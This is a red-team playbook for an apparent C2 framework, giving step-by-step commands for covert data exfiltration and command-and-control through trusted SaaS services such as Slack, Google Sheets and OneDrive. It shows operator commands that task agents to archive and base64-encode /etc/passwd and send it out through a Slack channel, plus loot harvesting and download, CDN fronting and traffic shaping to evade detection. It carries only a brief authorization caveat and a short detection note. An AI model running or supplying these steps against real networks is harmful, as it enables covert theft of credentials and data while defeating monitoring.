# Playbook 3 — Stealth Exfiltration & C2 over LoTS

**Goal:** Collect results and move them out of the network asynchronously via
*Living-off-Trusted-Sites* — the C2 traffic looks like normal SaaS usage
(Slack/Google Sheets/Notion/MS-Graph-OneDrive/Dropbox/S3), encrypted with
NaCl secretbox under `$MESH_PSK`.

> ⚖️ Only within authorized scope. Exfiltration of real data belongs within the
> agreed frame; prefer synthetic marker data in testing.

---

## Prerequisites

- `$MESH_PSK` (channel crypto) and `$LOTS_TOKEN` (backend access) exported.
- A backend account/token for one of the channels:
  `slack | sheets | notion | msgraph | dropbox | s3`.

## Model

LoTS is an **asynchronous** channel: the operator drops tasks into the trusted
site, the agent beacons there, fetches tasks, executes, and drops results back.
The operator reads them with `recv`. No direct socket to the agent is needed.

```
Operator ──seal(task, PSK)──▶  Trusted Site  ◀──beacon/poll──  Agent
Operator ◀──recv/open(PSK)──   (Slack/Sheets/…)  ──seal(result)──▶
```

## Step 1 — Post a task over LoTS (operator)

```sh
export MESH_PSK='…'
export LOTS_TOKEN='xoxb-…'          # e.g. Slack bot token

# usage: lots send <backend> <resource> <agent|*> <command...>
lots send slack C0ABCDEF '*' whoami                 # to all agents on the channel
lots send slack C0ABCDEF <agentID> "tar czf - /etc/passwd | base64"
```

`<resource>` is backend-specific: Slack channel ID, sheet ID, Notion page,
MS-Graph OneDrive subfolder (`-` = default), Dropbox/S3 path.

## Step 2 — Retrieve results (operator)

```sh
# usage: lots recv <backend> <resource>
lots recv slack C0ABCDEF
```

The output is opened locally with `$MESH_PSK`; only PSK holders can create tasks
**and** read results.

## Step 3 — Larger loot over the direct stream (alternative)

For files you want immediately and directly (not async), when a mesh path to the
peer exists:

```sh
use <peerID>
harvest                       # collects locally, lists paths
download /tmp/loot.tar.gz ./loot/acme-loot.tar.gz
```

`download`/`upload` run over the libp2p stream (envelope-encrypted), not over
LoTS — faster, but it requires a direct mesh connection.

## Step 4 — Channel choice & fronting

- **Blend in:** pick the backend that is already used in the target environment
  (Slack in a Slack shop, MS-Graph/OneDrive in an M365 shop).
- **CDN fronting** (IOC-R6) is available as a transport layer to hide the real
  backend domain behind a CDN edge.
- Traffic shaping (padding/jitter/cover) is active in the transport, so beacon
  timing does not stand out as a fixed cadence.

---

## OpSec Notes

- **Async by design:** no persistent socket, no fixed beacon cadence → little
  network silhouette. But latency-bound (poll interval).
- All payloads are secretbox-sealed; a compromised backend account without the
  PSK shows only noise.
- Token only via `$LOTS_TOKEN` — never in the command history.

## Rest-Gaps (honest)

- The usability of each backend depends on a valid token + API availability;
  test the specific channel before the engagement.
- LoTS is an **exfil/C2 channel**, not a high-bandwidth transfer — for large
  loot the direct stream (step 3) is more efficient, but less covert.

## Detection Pairing

- SaaS API anomaly (LoTS polling) as a network pattern is noted in `detection/`
  as an **open rest-gap** (needs telemetry grounding against the actual
  transport code). Until then: baseline the account's legitimate SaaS usage and
  alert on deviation (unusual bot-token activity, periodic reads/writes on an
  otherwise static resource).

➡ Continue with [Playbook 4 — Cleanup & Exit](cleanup-exit.md).
